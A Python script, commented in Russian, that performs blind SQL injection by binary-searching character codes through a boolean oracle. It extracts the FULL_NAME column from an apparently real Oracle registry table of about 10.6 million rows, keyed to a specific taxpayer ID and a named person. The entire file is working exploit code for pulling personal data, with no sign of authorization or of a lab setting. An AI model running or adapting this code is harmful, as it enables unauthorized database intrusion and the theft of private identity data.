"""Сэмплирование значения колонки слепым каналом: область видимости или таблица.

Нужно, чтобы понять, где именно лежит ФИО: в колонке REESTRFL_RN.FULL_NAME
(10,6 млн строк) или в другой таблице, из которой приложение берёт имя для
карточки.  Читаем код первых символов двоичным поиском в двух формах:

  scope — условие на видимые столбцы запроса: `UNP='100870774' AND ASCII(...)=code`
  table — прямая ссылка на таблицу: `ASCII(SUBSTR((SELECT FULL_NAME FROM
          REESTRFL_RN WHERE ROWNUM=1),1,1))=code`

Коды базы однобайтовые (cp1251): А-Я = 192..223, а-я = 224..255, пробел = 32.

Запуск:
    python3 tools/grp/sample.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

UNP = '100870774'
CARD_NAME = 'Готовко Ева Алексеевна'


def decode_cp1251(codes):
    out = ''
    for c in codes:
        if c == 32:
            out += ' '
        elif 192 <= c <= 223:
            out += chr(c - 32 + 1040) if c != 168 else 'Ё'
        elif 224 <= c <= 255:
            out += chr(c - 32 + 1072) if c != 184 else 'ё'
        else:
            out += '?'
    return out


def read_code(expr, lo=32, hi=255, steps=12):
    """Двоичный поиск кода одного символа по выражению `expr`."""
    while lo < hi and steps > 0:
        steps -= 1
        mid = (lo + hi) // 2
        ok, n, elapsed = raw_condition('%s BETWEEN %d AND %d' % (expr, lo, mid))
        if ok:
            hi = mid
        else:
            lo = mid + 1
    return lo


def read_text(expr_factory, length, label):
    codes = []
    for pos in range(1, length + 1):
        code = read_code(expr_factory(pos))
        codes.append(code)
        print('  %s позиция %2d: код %3d  %r' % (label, pos, code, decode_cp1251([code])))
    return codes


def main():
    print('== 1. область видимости запроса (UNP=%s) ==' % UNP)
    scope = lambda pos: "UNP='%s' AND ASCII(SUBSTR(FULL_NAME,%d,1))" % (UNP, pos)
    codes_scope = read_text(scope, 10, 'scope')
    print('  текст:', decode_cp1251(codes_scope))

    print()
    print('== 2. прямая ссылка на таблицу REESTRFL_RN (ROWNUM=1) ==')
    table = lambda pos: ("ASCII(SUBSTR((SELECT FULL_NAME FROM REESTRFL_RN "
                          "WHERE ROWNUM=1),%d,1))" % pos)
    codes_table = read_text(table, 10, 'table')
    print('  текст:', decode_cp1251(codes_table))

    print()
    print('== 3. есть ли в таблице строка с УНП %s ==' % UNP)
    for cond in ("EXISTS(SELECT 1 FROM REESTRFL_RN WHERE UNP='%s')" % UNP,
                 "EXISTS(SELECT 1 FROM REESTRFL_RN WHERE UNP='%s' AND FULL_NAME IS NOT NULL)"
                 % UNP):
        ok, n, elapsed = raw_condition(cond)
        print('  %-6s %4d B %.2fs  %s' % ('ИСТИНА' if ok else 'ложь', n, elapsed, cond[:88]))


if __name__ == '__main__':
    main()
